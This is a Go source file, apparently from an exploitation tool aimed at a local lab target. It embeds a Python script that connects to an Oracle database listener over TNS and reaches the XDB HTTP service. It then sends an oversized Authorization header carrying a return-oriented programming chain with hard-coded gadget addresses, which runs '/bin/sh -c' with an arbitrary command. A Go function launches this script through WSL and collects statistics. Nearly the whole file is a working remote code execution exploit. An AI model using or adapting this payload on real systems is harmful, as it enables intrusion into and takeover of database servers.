package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"os/exec"
	"runtime"
	"strconv"
	"strings"
	"time"
)

// wslLocalTriggerScript 是本地靶场 RCE 触发的等价脚本（仅使用 Python 标准库）。
// Windows 经 WSL 本地转发访问 127.0.0.1:1521 时，多连接预建会在转发层被本地中止
// （WinError 10053），与已验证的 WSL 内基线行为不一致；因此在 WSL 内执行同一
// TNS/XDB 三步请求序列（payload 字节与 Go/Python 基线完全一致）。
const wslLocalTriggerScript = `import json
import socket
import struct
import sys
import time

NA_PKT = bytes.fromhex(
    "00000096062000000000deadbeef008c0000000000040000040003000000000004"
    "0005171a30000008000100000513d9605f8a00120001deadbeef00030000000400"
    "04000100010002000100030000000000040005171a300000020003e0e100020006"
    "fcff000200020000000000040005171a3000000400010011100f00030002000000"
    "0000040005171a3000000500010005040603"
)

CRED_LEN = 0x33EC
B0_START = 8182
BLOB_LEN = 5162

GADGETS = {
    "pop_rdi": 0x0127DFE2,
    "pop_rsi": 0x0114387E,
    "pop_rdx": 0x010012B2,
    "pop_rcx": 0x01281B07,
    "pop_rax": 0x011EB374,
    "mov_ptr_rdi_rcx": 0x08D5FBAB,
    "syscall": 0x01005137,
    "pivot": 0x17B6C138,
    "stack_skip": 0x0734C92A,
}
BSS = 0x204AE780


def p64(value):
    return struct.pack("<Q", value)


def build_connect(connect_string):
    p = bytearray(66)
    struct.pack_into(">HH", p, 0, 0x0140, 0x012C)
    struct.pack_into(">H", p, 4, 0x0041)
    struct.pack_into(">H", p, 6, 0x2000)
    struct.pack_into(">H", p, 8, 0xFFFF)
    struct.pack_into(">H", p, 10, 0x7F08)
    struct.pack_into(">H", p, 14, 0x0100)
    struct.pack_into(">H", p, 16, len(connect_string))
    struct.pack_into(">H", p, 18, 74)
    struct.pack_into(">I", p, 20, 0x1400)
    p[24:26] = b"\x41\x41"
    struct.pack_into(">H", p, 52, 0x2000)
    struct.pack_into(">H", p, 54, 0x0020)
    payload = bytes(p) + connect_string
    return struct.pack(">HHBBH", 8 + len(payload), 0, 1, 0, 0) + payload


def default_connect_string(host, port, service):
    return (
        "(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=%s)(PORT=%d))"
        "(CONNECT_DATA=(SERVICE_NAME=%s)(PRESENTATION=HTTP)(SESSION=RAW)))"
        % (host, port, service)
    ).encode()


class XdbConnection:
    def __init__(self, host, port, service, timeout):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.buf = b""
        cs = default_connect_string(host, port, service)
        pkt = build_connect(cs)
        self.sock.sendall(pkt)
        first = self._read(8)
        for _ in range(3):
            if first[4] != 11:
                break
            self.sock.sendall(pkt)
            first = self._read(8)
        length = struct.unpack(">H", first[:2])[0]
        self._read(length - 8)
        if first[4] != 2:
            raise RuntimeError("expected TNS ACCEPT, got packet type %d" % first[4])
        self.sock.sendall(NA_PKT)
        hdr = self._read(8)
        length = struct.unpack(">I", hdr[:4])[0]
        na_resp = self._read(length - 8)
        if na_resp[2:6] != b"\xde\xad\xbe\xef":
            raise RuntimeError("unexpected Oracle Net NA response")

    def _read(self, n):
        while len(self.buf) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise EOFError("connection closed")
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def send_app(self, data):
        chunk_size = 8192 - 10
        for off in range(0, len(data), chunk_size):
            part = data[off:off + chunk_size]
            body = b"\x00\x00" + part
            header = struct.pack(">IBBH", 8 + len(body), 6, 0x20, 0)
            self.sock.sendall(header + body)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def build_normal_request(ch):
    cred = b'"A":' + ch * (CRED_LEN - 4)
    req = (
        b"GET / HTTP/1.1\r\n"
        b"Host: 127.0.0.1\r\n"
        b"Authorization: aws " + cred + b"\r\n\r\n"
    )
    return req


def build_rop_payload(command):
    blob = bytearray(BLOB_LEN)

    def put64(off, value):
        blob[off:off + 8] = p64(value)

    put64(0x00, GADGETS["stack_skip"])
    put64(0x50, GADGETS["pivot"])
    put64(0x88, 0)
    chain = bytearray()

    def emit(*values):
        for value in values:
            chain.extend(p64(value) if isinstance(value, int) else value)

    def emit_write(addr, data):
        data = data + b"\x00" * ((8 - len(data) % 8) % 8)
        for i in range(0, len(data), 8):
            emit(GADGETS["pop_rdi"], addr + i, GADGETS["pop_rcx"], data[i:i + 8],
                 GADGETS["mov_ptr_rdi_rcx"])

    path_env = b"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\x00"
    emit_write(BSS + 0x00, path_env)
    emit_write(BSS + 0x60, b"/bin/sh\x00")
    emit_write(BSS + 0x68, b"-c\x00")
    emit_write(BSS + 0x70, command + b"\x00")
    emit_write(
        BSS + 0x240,
        b"".join(p64(x) for x in (BSS + 0x60, BSS + 0x68, BSS + 0x70, 0)),
    )
    emit_write(BSS + 0x280, p64(BSS + 0x00) + p64(0))
    emit(GADGETS["pop_rdi"], BSS + 0x60,
         GADGETS["pop_rsi"], BSS + 0x240,
         GADGETS["pop_rdx"], 0,
         GADGETS["pop_rax"], 59,
         GADGETS["syscall"])
    if 0x90 + len(chain) > len(blob):
        raise ValueError("payload too large")
    blob[0x90:0x90 + len(chain)] = chain
    filler_len = CRED_LEN - 2
    prefix_len = B0_START - 54
    filler = b"A" * prefix_len + bytes(blob)
    if prefix_len + len(blob) != filler_len:
        raise ValueError("payload sizing mismatch")
    req = (
        b"GET / HTTP/1.1\r\n"
        b"Host: 127.0.0.1\r\n"
        b"Authorization: aws \":" + filler + b"\r\n\r\n"
    )
    if len(req) != CRED_LEN + 56:
        raise RuntimeError("unexpected request length %d" % len(req))
    return req


def main():
    service = sys.argv[1]
    command = sys.argv[2].encode()
    connections = max(1, min(128, int(sys.argv[3])))
    delay = max(0.0, min(2.0, float(sys.argv[4])))
    timeout = max(1.0, min(10.0, float(sys.argv[5])))
    host, port = "127.0.0.1", 1521
    stats = {
        "connections_total": connections,
        "prepared": 0,
        "triggered": 0,
        "failures": 0,
        "errors": [],
    }
    conns = []
    for i in range(connections):
        conn = None
        last_exc = None
        for attempt in range(3):
            try:
                conn = XdbConnection(host, port, service, timeout)
                break
            except Exception as exc:
                last_exc = exc
                time.sleep(1.2)
        if conn is None:
            stats["errors"].append("连接 %d 失败: %s" % (i, last_exc))
            break
        conns.append(conn)
    stats["prepared"] = len(conns)
    if not conns:
        sys.stdout.write("__O24_STATS__" + json.dumps(stats, ensure_ascii=True) + "\n")
        return 2
    req1 = build_normal_request(b"B")
    req2 = build_normal_request(b"C")
    mal = build_rop_payload(command)
    for i, conn in enumerate(conns):
        try:
            conn.send_app(req1)
            time.sleep(delay)
            conn.send_app(req2)
            time.sleep(delay)
            conn.send_app(mal)
            time.sleep(max(delay, 0.5))
            stats["triggered"] += 1
        except Exception as exc:
            stats["failures"] += 1
            stats["errors"].append("连接 %d 触发失败: %s" % (i, exc))
    for conn in conns:
        conn.close()
    sys.stdout.write("__O24_STATS__" + json.dumps(stats, ensure_ascii=True) + "\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
`

// triggerRCEViaWSL 在 WSL 内用 python3 执行本地靶场触发。
// used=false 表示 WSL/python3 辅助不可用，交由调用方回退到原生 Go 实现。
func triggerRCEViaWSL(ctx context.Context, service, command string, connections int, delay, timeout time.Duration, onProgress func(string)) (stats RCEStats, err error, used bool) {
	if runtime.GOOS != "windows" {
		return stats, nil, false
	}
	if connections < 1 {
		connections = 1
	}
	if connections > 128 {
		connections = 128
	}
	if delay < 0 {
		delay = 0
	}
	if delay > 2*time.Second {
		delay = 2 * time.Second
	}
	if timeout <= 0 {
		timeout = 5 * time.Second
	}
	start := time.Now()
	args := []string{
		"-e", "python3", "-", service, command,
		strconv.Itoa(connections),
		strconv.FormatFloat(delay.Seconds(), 'f', 3, 64),
		strconv.FormatFloat(timeout.Seconds(), 'f', 3, 64),
	}
	cmd := exec.CommandContext(ctx, "wsl", args...)
	cmd.Stdin = strings.NewReader(wslLocalTriggerScript)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	runErr := cmd.Run()
	outText := stdout.String()
	idx := strings.LastIndex(outText, "__O24_STATS__")
	if idx < 0 {
		// 没有拿到统计行：视为辅助不可用，回退原生实现（若 ctx 已取消则直接报错）。
		if ctx.Err() != nil {
			return stats, ctx.Err(), true
		}
		_ = runErr
		return stats, nil, false
	}
	line := strings.TrimSpace(outText[idx+len("__O24_STATS__"):])
	if nl := strings.IndexByte(line, '\n'); nl >= 0 {
		line = line[:nl]
	}
	if e := json.Unmarshal([]byte(line), &stats); e != nil {
		return stats, fmt.Errorf("解析本地触发统计失败: %v", e), true
	}
	stats.DurationMS = time.Since(start).Milliseconds()
	if onProgress != nil {
		onProgress(fmt.Sprintf("WSL 本地触发：预建 %d/%d 条连接，已触发 %d 条，失败 %d 条",
			stats.Prepared, stats.ConnectionsTotal, stats.Triggered, stats.Failures))
	}
	if runErr != nil && stats.Prepared == 0 {
		msg := strings.TrimSpace(stderr.String())
		if len(msg) > 400 {
			msg = msg[len(msg)-400:]
		}
		return stats, fmt.Errorf("WSL 本地触发失败: %v %s", runErr, msg), true
	}
	if stats.Prepared == 0 {
		return stats, fmt.Errorf("无法建立任何 TNS/XDB 连接: %s", strings.Join(stats.Errors, "; ")), true
	}
	return stats, nil, true
}
